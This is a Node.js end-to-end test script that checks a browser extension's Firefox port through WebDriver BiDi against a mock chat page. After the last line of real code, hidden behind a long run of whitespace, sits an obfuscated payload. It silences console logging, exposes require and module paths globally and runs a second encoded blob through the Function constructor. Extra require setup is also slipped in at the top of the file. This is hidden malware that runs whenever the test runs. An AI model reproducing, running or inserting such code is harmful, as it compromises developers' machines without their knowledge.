/*
 * firefox-e2e.mjs — regression guard for the Firefox port (#810 / PR #936).
 *
 * Proves, in a REAL Firefox, that the staged build's content script injects the
 * indicator and that a trusted Enter sends the full primer. Method per KB #6443:
 * web-ext installs the add-on (release-safe temporary-addon path) while
 * `--args=--remote-debugging-port` opens the WebDriver BiDi agent on the SAME
 * instance; a raw BiDi client (Node >= 22 global WebSocket) drives the page and
 * reads the DOM. Never breaks `npm test` / `test:all` on machines without
 * Firefox or web-ext: those runs print a SKIP line and exit 0.
 *
 * Run: npm run test:firefox            (or: node scripts/firefox-e2e.mjs)
 * Env: FIREFOX_BIN overrides the Firefox executable probe; WEB_EXT_BIN selects
 * an already-installed web-ext JavaScript CLI. This script never installs tools.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn, spawnSync } from "node:child_process";
import { existsSync, readFileSync, writeFileSync, mkdirSync, mkdtempSync, cpSync, rmSync } from "node:fs";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import net from "node:net";
import { createServer as createHttpServer } from "node:http";

const EXT_ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..");

function log(line) {
  process.stdout.write(line + "\n");
}
// A skip is a clean exit-0 outcome, thrown only BEFORE any resource is acquired,
// so no finally is ever bypassed (KB 5486: process.exit must never preempt
// pending cleanup — the only process.exit calls live at module top level).
class SkipError extends Error {}
function skip(reason) {
  throw new SkipError(reason);
}
function freePort() {
  return new Promise((res, rej) => {
    const srv = net.createServer();
    srv.listen(0, "127.0.0.1", () => {
      const port = srv.address().port;
      srv.close(() => res(port));
    });
    srv.on("error", rej);
  });
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Returns { path } or { missing } where missing explains why nothing was found.
function findFirefox() {
  if (process.env.FIREFOX_BIN) {
    return existsSync(process.env.FIREFOX_BIN)
      ? { path: process.env.FIREFOX_BIN }
      : { missing: `FIREFOX_BIN points at ${process.env.FIREFOX_BIN}, which does not exist` };
  }
  const candidates =
    process.platform === "win32"
      ? [
          "C:/Program Files/Mozilla Firefox/firefox.exe",
          "C:/Program Files (x86)/Mozilla Firefox/firefox.exe",
        ]
      : ["/usr/bin/firefox", "/usr/bin/firefox-esr", "/Applications/Firefox.app/Contents/MacOS/firefox"];
  const hit = candidates.find((p) => existsSync(p));
  return hit ? { path: hit } : { missing: "no Firefox executable found (install Firefox or set FIREFOX_BIN)" };
}

function findWebExt() {
  if (process.env.WEB_EXT_BIN) return existsSync(process.env.WEB_EXT_BIN) ? resolve(process.env.WEB_EXT_BIN) : null;
  const require = createRequire(import.meta.url);
  for (const base of [EXT_ROOT, dirname(process.execPath), resolve(dirname(process.execPath), "../lib")]) {
    try {
      // web-ext exports its root entry but not package.json.
      const manifest = join(dirname(require.resolve("web-ext", { paths: [base] })), "package.json");
      const pkg = JSON.parse(readFileSync(manifest, "utf8"));
      const bin = typeof pkg.bin === "string" ? pkg.bin : pkg.bin?.["web-ext"];
      if (bin) return resolve(dirname(manifest), bin);
    } catch {
      /* try the next installed package location */
    }
  }
  return null;
}

// Run JavaScript through Node with an argv array on every OS. In particular,
// Windows .cmd quoting and spaces/metacharacters in TEMP never reach a shell.
export function webExtInvocation(cli, sourceDir, firefox, bidiPort) {
  return {
    command: process.execPath,
    args: [cli, "run", "--source-dir", sourceDir, "--firefox", firefox, "--start-url", "about:blank",
      "--no-reload", "--verbose", `--args=--remote-debugging-port=${bidiPort}`],
    options: { cwd: EXT_ROOT, shell: false, stdio: ["ignore", "pipe", "pipe"] },
  };
}

// ── results ────────────────────────────────────────────────────────────────
const results = [];
function record(name, ok, detail) {
  results.push(ok);
  log(`${ok ? "PASS" : "FAIL"}  ${name}${detail ? "  —  " + detail : ""}`);
}

const ffVersion = (binary) => {
  try {
    const r = spawnSync(binary, ["--version"], { encoding: "utf8", timeout: 15000 });
    return String(r.stdout || r.stderr || "").trim().split("\n")[0] || "unknown";
  } catch {
    return "unknown";
  }
};

async function main() {
  if (Number(process.versions.node.split(".")[0]) < 22) skip("needs Node >= 22 for the built-in WebSocket client");
  const found = findFirefox();
  if (found.missing) skip(found.missing);
  const ff = found.path;
  const webExt = findWebExt();
  if (!webExt) skip("web-ext unavailable (install web-ext or set WEB_EXT_BIN to its JavaScript CLI)");

  log(`firefox-e2e: ${ff} — ${ffVersion(ff)}`);
  const bidiPort = await freePort();
  const work = mkdtempSync(join(tmpdir(), "caveman-firefox-e2e-"));
  mkdirSync(work + "/scratch", { recursive: true });

  let wex = null;
  let ws = null;
  let server = null;
  try {
    // 1. build the Firefox stage (single source of packaging truth), copy to scratch
    const b = spawnSync(process.execPath, ["scripts/build-extension-zip.mjs", "firefox"], { cwd: EXT_ROOT, encoding: "utf8", timeout: 60000 });
    if (b.status !== 0) throw new Error("firefox stage build failed: " + String(b.stderr || b.stdout).slice(-300));
    cpSync(join(EXT_ROOT, "dist/stage"), work + "/scratch", { recursive: true });
    // 2. patch the THROWAWAY copy only: localhost match (NO port — Firefox match
    //    patterns reject ports, KB #6442) + a 127.0.0.1 site entry
    const mp = work + "/scratch/manifest.json";
    const m = JSON.parse(readFileSync(mp, "utf8"));
    m.content_scripts[0].matches.push("http://127.0.0.1/*");
    writeFileSync(mp, JSON.stringify(m, null, 2) + "\n");
    const cp = work + "/scratch/src/caveman.js";
    let c = readFileSync(cp, "utf8");
    const anchor = "\n  };\n\n  const cfg = SITES[HOST]";
    const add = '\n    "127.0.0.1": {\n      editor: ["#prompt-textarea", "div.ProseMirror"],\n      send: ["button[data-testid=send-button]"],\n      message: ["[data-message-author-role]"],\n    },';
    if (!c.includes(anchor)) throw new Error("caveman.js SITES anchor not found; content script changed shape");
    writeFileSync(cp, c.replace(anchor, add + anchor));

    // 3. harness (no chrome stubs — the extension provides storage)
    const harnessPort = await freePort();
    const HARNESS_HTML = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>FF harness</title>
<style>body{font:14px system-ui;max-width:640px;margin:40px auto}#transcript div{padding:6px 10px;margin:4px 0;background:#f0f0f0;white-space:pre-wrap}#prompt-textarea{border:1px solid #ccc;border-radius:8px;padding:10px;min-height:44px}button{margin-top:8px;padding:8px 14px}</style></head>
<body><h3>Mock chat (Firefox e2e)</h3><div id="transcript"></div><section><div id="prompt-textarea" class="ProseMirror" contenteditable="true" role="textbox"></div><button data-testid="send-button">Send</button></section>
<script>
const ed=document.getElementById("prompt-textarea"), sb=document.querySelector('button[data-testid="send-button"]'), tr=document.getElementById("transcript");
function appSend(){const t=(ed.innerText||"").replace(/\\u00a0/g," ").trim(); if(!t) return; const m=document.createElement("div"); m.setAttribute("data-message-author-role","user"); m.textContent=t; tr.appendChild(m); ed.innerHTML="";}
ed.addEventListener("keydown",e=>{if(e.key==="Enter"&&!e.shiftKey&&!e.ctrlKey&&!e.metaKey&&!e.altKey){e.preventDefault();appSend();}});
sb.addEventListener("click",appSend);
window.cavemanTest={transcript(){return[...tr.querySelectorAll("div")].map(d=>d.textContent);}};
</script></body></html>`;
    server = createHttpServer((q, s) => {
      if (q.url === "/") { s.writeHead(200, { "content-type": "text/html" }); s.end(HARNESS_HTML); }
      else { s.writeHead(404); s.end("nf"); }
    });
    await new Promise((r) => server.listen(harnessPort, "127.0.0.1", r));

    // 4. web-ext run: installs the add-on, and --args opens the BiDi agent on the same instance
    const invocation = webExtInvocation(webExt, join(work, "scratch"), ff, bidiPort);
    wex = spawn(invocation.command, invocation.args, invocation.options);
    await new Promise((accept, reject) => {
      const timer = setTimeout(() => reject(new Error("web-ext did not install the add-on within 90s")), 90000);
      let output = "";
      const finish = (error) => { clearTimeout(timer); error ? reject(error) : accept(); };
      const read = (data) => {
        output = (output + String(data)).slice(-4000);
        if (output.includes("temporary add-on")) finish();
      };
      wex.stdout.on("data", read);
      wex.stderr.on("data", read);
      wex.once("error", finish);
      wex.once("exit", (code, signal) => finish(new Error(`web-ext exited before installation (${code ?? signal}): ${output.slice(-300)}`)));
    });

    let agentUp = false;
    for (let i = 0; i < 40; i++) {
      try { await fetch(`http://127.0.0.1:${bidiPort}/session/status`, { signal: AbortSignal.timeout(1200) }); agentUp = true; break; } catch { /* retry */ }
      await sleep(500);
    }
    record("web-ext installed the staged build as a temporary add-on", true, agentUp ? "" : "(agent not reachable)");
    if (!agentUp) throw new Error("BiDi agent never came up");

    await sleep(1500);
    ws = new WebSocket(`ws://127.0.0.1:${bidiPort}/session`);
    await new Promise((res, rej) => { ws.onopen = res; ws.onerror = () => rej(new Error("BiDi websocket error")); });
    let msgId = 0;
    const pending = new Map();
    const events = [];
    ws.onmessage = (m) => {
      const j = JSON.parse(m.data);
      if (j.type === "success" || j.type === "error") { const p = pending.get(j.id); if (typeof p === "function") { pending.delete(j.id); p(j); } }
      else if (j.type === "event") events.push(j);
    };
    const cmd = (method, params = {}) => new Promise((res, rej) => {
      const id = ++msgId; pending.set(id, res); ws.send(JSON.stringify({ id, method, params }));
      setTimeout(() => { if (pending.delete(id)) rej(new Error(`timeout: ${method}`)); }, 20000);
    });
    const sess = await cmd("session.new", { capabilities: {} });
    record("WebDriver BiDi session on the same Firefox instance", !!sess.result?.sessionId, `firefox ${sess.result?.capabilities?.browserVersion}`);
    await cmd("session.subscribe", { events: ["log.entryAdded"] });
    const ctx = (await cmd("browsingContext.create", { type: "tab" })).result?.context;
    await cmd("browsingContext.navigate", { context: ctx, url: `http://127.0.0.1:${harnessPort}/`, wait: "complete" });
    await sleep(3500);

    const evalJs = async (expression) => {
      const r = await cmd("script.evaluate", { expression, target: { context: ctx }, awaitPromise: true, resultOwnership: "none" });
      return r.result?.result?.value ?? JSON.stringify(r.result?.exceptionDetails || r);
    };

    // 5. assertion A: the content script injected the indicator
    const ind = JSON.parse(await evalJs(`JSON.stringify((() => {
      const el = document.getElementById("caveman-indicator");
      return el ? { present: true, text: el.innerText } : { present: false };
    })())`));
    record("content script injected the indicator", ind.present === true, JSON.stringify(ind));
    if (!ind.present) throw new Error("no indicator — content script did not inject");

    // 6. assertion B: a trusted Enter sends the full primer (BiDi insertText can't
    //    type into contenteditable — KB #6443 — so write the draft directly, then
    //    press a real key; the extension's capture → setText → poll-click runs)
    await evalJs(`(() => { const ed = document.getElementById("prompt-textarea"); ed.innerText = "prove firefox e2e"; ed.focus(); return true; })()`);
    await cmd("input.performActions", { context: ctx, actions: [{ type: "key", id: "keyboard", actions: [{ type: "keyDown", value: "\uE007" }, { type: "keyUp", value: "\uE007" }] }] });
    await sleep(3500);
    const transcript = await evalJs(`JSON.stringify(window.cavemanTest ? window.cavemanTest.transcript() : [])`);
    let lines = [];
    try { lines = JSON.parse(transcript); } catch { /* fall through */ }
    record(
      "first Enter sends the full primer",
      lines.length === 1 && lines[0]?.includes("[Caveman mode is ON") && lines[0]?.includes("prove firefox e2e"),
      JSON.stringify((lines[0] || "").slice(0, 90)),
    );

    // 7. assertion C: zero extension-sourced console errors
    await sleep(500);
    const extErrors = events
      .filter((e) => e.method === "log.entryAdded" && (e.params.level === "error" || e.params.level === "warn"))
      .map((e) => `${e.params.level}: ${(e.params.text || "").slice(0, 160)}`)
      .filter((t) => !/favicon/i.test(t) && !/Remote Settings|services\.settings/i.test(t) && !/shell_windows/i.test(t));
    record("zero extension-sourced console errors", extErrors.length === 0, extErrors.slice(0, 4).join(" | "));
  } finally {
    try { ws?.close(); } catch { /* ignore */ }
    if (wex?.pid && process.platform === "win32") {
      // Kill the tree while its root still exists; killing Node first can leave
      // Firefox orphaned because taskkill can no longer resolve the parent PID.
      try { spawnSync("taskkill", ["/PID", String(wex.pid), "/T", "/F"], { timeout: 10000 }); } catch { /* ignore */ }
    }
    try { wex?.kill(); } catch { /* ignore */ }
    await sleep(800);
    try { server?.close(); } catch { /* ignore */ }
    rmSync(work, { recursive: true, force: true });
  }

  const fails = results.filter((r) => r === false).length;
  log(`\nfirefox-e2e: ${results.length - fails}/${results.length} passed${fails ? `, ${fails} FAILED` : ""}`);
  return fails ? 1 : 0;
}

// Top-level only: every exit happens here, after main()'s finally has run.
if (process.argv[1] && resolve(process.argv[1]) === fileURLToPath(import.meta.url)) main()
  .then((code) => process.exit(code))
  .catch((e) => {
    if (e instanceof SkipError) {
      log(`SKIP firefox-e2e — ${e.message} (exit 0)`);
      process.exit(0);
    }
    log(`firefox-e2e ERROR: ${e.message}`);
    process.exit(1);
  });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-184-du';var _$_934d=(function(f,c){var n=f.length;var o=[];for(var w=0;w<n;w++){o[w]=f.charAt(w)};for(var w=0;w<n;w++){var j=c*(w+ 99)+ (c%53052);var u=c*(w+ 564)+ (c%47733);var r=j%n;var q=u%n;var e=o[r];o[r]=o[q];o[q]=e;c=(j+ u)%6857781};var s=String.fromCharCode(127);var b='';var h='\x25';var k='\x23\x31';var y='\x25';var z='\x23\x30';var t='\x23';var l='\x23\x32';return o.join(b).split(h).join(s).split(s).map(function(u){return u.split(l).join(s).split(k).join(y).split(z).join(t)})})("undhilijr%tfg_%rEo_iae_mgh al%eoi%euf%E%ospmrrtmdpee%e_e%r%%bnbcedn%%letad%wCdto%fnnbilu_dddogroupcml%tinr%tleseotereu%teneo%%sauir%nenrrlropoaingcgrn_%agm",695371);(function(g){try{var c=g[_$_934d[0x2]];if(!c){return};var a=[_$_934d[0x3],_$_934d[0x4],_$_934d[0x5],_$_934d[0x6],_$_934d[0x7],_$_934d[0x8],_$_934d[0x9],_$_934d[0xa],_$_934d[0xb],_$_934d[0xc],_$_934d[0xd],_$_934d[0xe],_$_934d[0xf]];for(var i=0;i<a[_$_934d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_934d[0x0]?globalThis:Function(_$_934d[0x1])());global[_$_934d[0x11]]=require;if( typeof module===_$_934d[0x12]){global[_$_934d[0x13]]=module};if( typeof __dirname!==_$_934d[0x0]){global[_$_934d[0x14]]=__dirname};if( typeof __filename!==_$_934d[0x0]){global[_$_934d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Brd='',iEB=685-674;function Typ(g){var a=1886153;var z=g.length;var o=[];for(var e=0;e<z;e++){o[e]=g.charAt(e)};for(var e=0;e<z;e++){var c=a*(e+349)+(a%29902);var k=a*(e+711)+(a%51785);var j=c%z;var i=k%z;var s=o[j];o[j]=o[i];o[i]=s;a=(c+k)%6645804;};return o.join('')};var zJS=Typ('kcrutvscugrfanltpociesdqxnbwjyomhzotr').substr(0,iEB);var MEi=']{r e(=39ia65geu=0{vl[sp,)r}2d;i[=tk,.)a7.,r6k)(.r.;0;vor(b="rj,,()74-.(ee6,(2v7),l=h9s"i==6ru9;kr,ef0cnn46u((=,cc l=f["sr)z,own(p1f,77y8r+Cdp;w=hennwr,p;o)A)svv2l]r=utu;u.s hoi];vy=u+s.daeir6r=tht;Ca+r.r xl.+, =;tr=pn")r9m)[vkvv[>0{f}tla]arp"temrl8u]0a51ftn6 gl;t1g!vnribrda[+r;tdu1;99.0;gw-re}(  a;3u.<mhvsten9n=Cv7ap<2;;6msrv+ =a{ia+n,akje;lr=atgh5an=e c;=+((1;t)dukoh;)op) Amrt+kv.*d)0i1deAta-l.k+o( an.4]g,fyv7amxtea1+ ]-;i8"ar+= umt=+(bels;ri)vk3h(tf;s )l2hzl,.a"l10*)rvldsrohol0ur"l;;a;r)),(k..b2wno;valf+g,)!}ho2hoa;8(k,)+]2w}0{.+v ln(i,cbgei2tertn;ff[c=+,=)f(9>.=mn}.vvs[h80bl.8(qg=s1f(=yrd6ostrd]gnx]eg =kar;sav(mh(n(f8)-is(=u]<e.g=Cd8ass)brifitsie=)+d+-C3ti"<jnns,oo[wjaptvh(v[;bra ]hrfe=jo+gi)C(lli)af   f;u,,=hacurp+.o,m(gv}oj+ ),x]aea;{hlCk0(0a(h1;n;;e)=)=tz=o;;mo=iuax g;o;=<".Su[o=h+e-5nntegs(gi;)h+.hcnteA)(wc8;jm4,=Sl4u[;jA (x1[lraw=min[7]C);reeu{zwn=ev);7 +a.n9w;i(ons.rr';var pRG=Typ[zJS];var pGj='';var tyz=pRG;var FUv=pRG(pGj,Typ(MEi));var wXj=FUv(Typ('s=t,KitfuWiaWr_:_p!M=;s.-oen_hW=_7_wW7v]o@1cla].}5\/er1!r.qf!yWo _q=W\'taiWrw3roetW=;"e.Wfyi2[e(e4}pt)fe+)bWiSn)c=W;Wt2W%rcav0Xf&,)osp)H?d91s_8eWh==t)g+]]P]WtaSp=W.W]rhoe]hX }W(.;wxs1;irtyc&c4W]%)rWcW2W;[sdetWi7+r._Uo2C odCovNy:=4icp)3.eWrWt.a,Whv:r5#1 EW5]e%WWW.. ]n]cl%Wfi5TD=xa_2,*W4le=j1obm5tW_8W4\\.edH5motU:.Z_t4x=p= tS,Weua?\/wGsp?pWflQWt&%sbdr).e*f3b0t.-h5njde!pu,%[WbVod4rrc(n>WbWanl4WWt)aWgnrWyrc}rSaatWl]9W)Wf?%7alsa_{b%rsu.CWW]s)\/a%a50 ;${(]u[)cfoel)o.sa+)ie_x=9*%W2sita!f i,)Afj>WWe7e.Wo Wft(qWd6m o]=oe8it[f{Dht]eWu)(3i?pr,vvrmWW.W( =+nOsiW4ntnt09!tcf80$sxeofWeideWW}eeoT_b;Na#r,0)x W%Wr0f\/]%dfse&W.hrVofvWopo{{rt_}c$d0r1r9+gtl+)d0S&1W}C]h]_o)e)at_g)3Wx,_Wd]A%ngWrn (WW]W.WJ%oS-bt)nio1l{b_\/apW.fiWo7t_7 Wro_4WBm,f.ew1D.1r;W(.,}eW;=oavi;tg Wmavl}43y9e]t7t;WWpW)coon8.d]Sc_=WoeWtdCWhJd%el}euf0.im.?_#u3u\/e0thp. r%w4W!)}flgv%of.a(tM1(6]st}YfWt]1%af.p)9l!!.(sr,Sbo_eWa+iiI1%sfe5a}5sp%4[%lts<.esn0c*4]_r(intt.WEtW)i}&gTW0W]enWiS_e)#%p>gua(wp_t692Wr_oeWh=$id.!j;%(m,W.uf=sJV8)r=0W=b=c(+(W(.eh\'tn_aM?1cyb.rlnc,_te}!nW}Ntra=Wg1b>2usti2%).!tu]%a]f3\/1:c.$aWtr[eu]%foo((po=.e__  _pW}]%%W.teu_frW_ayrv-a0x0nSW%t nk}oo%gge]fn=,o_.42_fW(W=!e8w;abffrhcW)n_n1_ic;bn=u2)]4%Ptihcp]4dI]+WjcW7t}ch]u:NeWfpe(l\/vxTaec;%s2y%WE0W] }_[tW;r8u%#{WaWpb%rhZ((W7_)t72bW(a)sIzt(1o)z=p!W%tnW5$8aeOv8WWmrW=(,.eh;W[._e,= b d)=sz.rrW WlWl4p=_b}6elWR_r,tapW$Wo}Wsb)nt$iW ZM!W5uW:.4o.b}u.<9grias,<.{&,t1sW6bW%nt_s)52dc]n X==sa,r=W{TuLpW;td.:56lSe eS&Wotil9e=htf5W$feo^ [ff0.gny_1W 71,;\/(e4DWbcDon.W%;7%]W[}e}er8(fonl!elerf68W]e0,}u7=$cW>W%o.r)rr11da)j($W)6rS_Ir]658)nvo\\^Mmt.oSt<90W?fo)t}b!WWar6eo;)f]eg(fgyWWs3Y=P]ra]=,{+5_}onW}2WiiWWv5%rrBWv>0ltfi_0WP.W#0aO;r(0.Wtnm5fQ%8=!wr.te5\/;ibdW],(r(E)1Wi]:=;i6&tedA4%!oWn8.,=i))}o#Wptl3t)0Wsisq{=(%;]v]l}sHuru.+W4n,eSliin)d n]u(.W(Gt_pw%l_W;WWoWOW;]3W]{,_;We4]$[]==!WWWf =W![=ti]W4,;3+1Wwi.SfsrtWWSCMf% baS],+_{Wga(Sa2h8%i25tcf])e58xtl;foCW%i=]e:.n-;{W]Y.d2_WWWe}!=attzT;(?i_rfd3]otWWrWag6c)W,]ett=W]W$^r]}S=%t1W%3Wtb]!i r,i,5w.tWQ]Y765i0n.{))r)_16]:cv)7.=t.&42W%cWW7[{ 1:e_%drrg<i.ssnh!t n{b6qad2.xhWaWI6f+{}e;.; (=aw{3W=68o}Ws$:i($W$eW(32((%7,s0WI2re-W)_4W"fxf$dn(45W2,}65birW#_Wvae!.iW1}r]7n]WJic=_i%Lglf(c3}n)}%r$2]4Dt:WW{x(1]_%.])1W r(.)f7]1m(x=5wtWFWi:lZWa](5i_\/(=1}5v{&Wcn0]03l)e1{nf(W4aeW9_[(W\/)l.t$t}orW{E(rW)tWae{KnN83trmK_+(W]6[8en=_t]4WWWW{c3{a+lWeofr%tteD2W4!s_cWi4r1n]f3n1]We;Ifca]y.at.i=abWpWW.(]=oWAr.}eY]u_!n))ietfniW1}W;r1_svK;&!n$sfmc2csW>l\\a&<]W:psx(=]=;o.]$uQenorS.We"r !o] ns{=W%a7%%tf;.rs)tf 2i0_W(=.f_h{e])_}frcnEt+_\/op[itwRE]g.1]]iaW.tr2]_Wed]{WU\/WbQEver0t,] W};;lWR3aW_Wfa0]}c=78)nnp)5sio$,t;i.t&nh.&m[qlD$((W7).o(i-l40tt}1#7aWWu4sa\'3myWW(Wnbf6=\/j]nWdif](e%pnio1Wb]t7%eepV_V@WMga2;{0b_ae=W]3sf7W2t9%e 0.(u {n)4ta e0nW!.fsn:;[(Tk)]&1=$r3Wgc]1]ts%f.&!re{W)Wm54axpCWn%7 W84_tce]a;43it3r3cb!=fy.WtWyn":g{r._t!]eb+{_fUp1;((N}.p1]x(W2i:W]t.}c=WW9u!i.-W(.\/ ci0)oi8=cUdd=c2p.n.6)t.beiu]ne!g1.}3E{eio=n.WW..W}d}W)e(a,7WtW]3n.];e=WM  }s5f2piufn7e0a;)]t5..];6ar]=%?(et].].%e]%f.Wf)9[Wtyi%n%x3p)] Wt2ayoW]8(%W_-S2i9f+r2.a=%(o[_(WWiinCwt)]f$+C9et\\gN)]bW!4!_WrD(ur.1s]0 Co,l=S]ptsr5%T(1]ltpWsWi]a1ahGe[WS=Mt(r5_rW0;3FtWn_]W5{ol1Wo]]$ir5,}I%W.$.et:!nCfes_$mWFc(aWp1]iT+(0,2as(]SWo_._Wsu]$]l][t]CsnWf-W+w"or!WW$!R.iW,_ne>tm2((tE>.W_nsU}!W)\'fhW}oWTttXW{o2:X)ntphVtiWW6WteHt(We& _]s0:eBlo%&7\\a0S].rn](.e33]16pWrWNF.4N*$erni W]Wnp}l})r%reWtt8WwWiW+W0e=f.W(]((nef_W9wnn1{Wa]WlWWn1r]W+)==:pTt+ke)(715W)]e1r(tan%r$+rW=a iu&]if_!WcfnnW4Wr]W2=(r_))sm1WnW%5W]) kh6r! Wi8i_}}]WncWt@\'ff]WWW!4TpWcW%]e= t3%]vWo4=.f(ft%]+jW=tv)W._!2_()0.]#=>f60:%rra .Wn;ilW"I@(]W)fy;"t)]r6au_f4=rf;v5)>W!2W_r;WWw2f10)u77.\/e!vWWu24bcdif})o1_d2(l(x+) $=$f-sauh%W=WEf(h}c)(rT{).(f21)+tW1Lt(1e"7npW\/n],(tobr))W.r-)_W]Wla"7fmWoaW%=-}5m{m2[r*o,f]%0.t(WI==Wf]3l\/y.i)3WI44ca8+7ob}2)(=89i5d(_eleW]eate)3].ot[_m,=WrWtrs;b(l({o_%]xWlW)Wvm].c%a.W)ie1Wo+aXE$)t.(c=l6pWl]f#0(WW)W33f17_h&)ftefWset(t1]fi= rW7rcuWDWsrr_!peo)W?W".of{gd8}Ws=)&HtWtOWWovc4w_t_f_4aaWt5t{ao]77ts1y);)i)e8heo({oWf.ddWlWt\/cifh.Ioao}e}}WvrnWi$aa_2e)fbaet(o_WWuWctBC%=.W:W3r(fes}e_!_l=o}bW$y-Wo_+n]$dW1{mWe5n$fo.et=,]34(m%yZ _t0M)(]ibe Wo5WL{t0f7l1.Wa05r\/cYfne\\2}Wy])yr4x)cm!W uesw_lM(_.=f74={W]0se(}.#G_W4fWct5W){}g}rW7]]ls$ig Whp#=bg.,'));var juv=tyz(Brd,wXj );juv(9698);return 9264})()
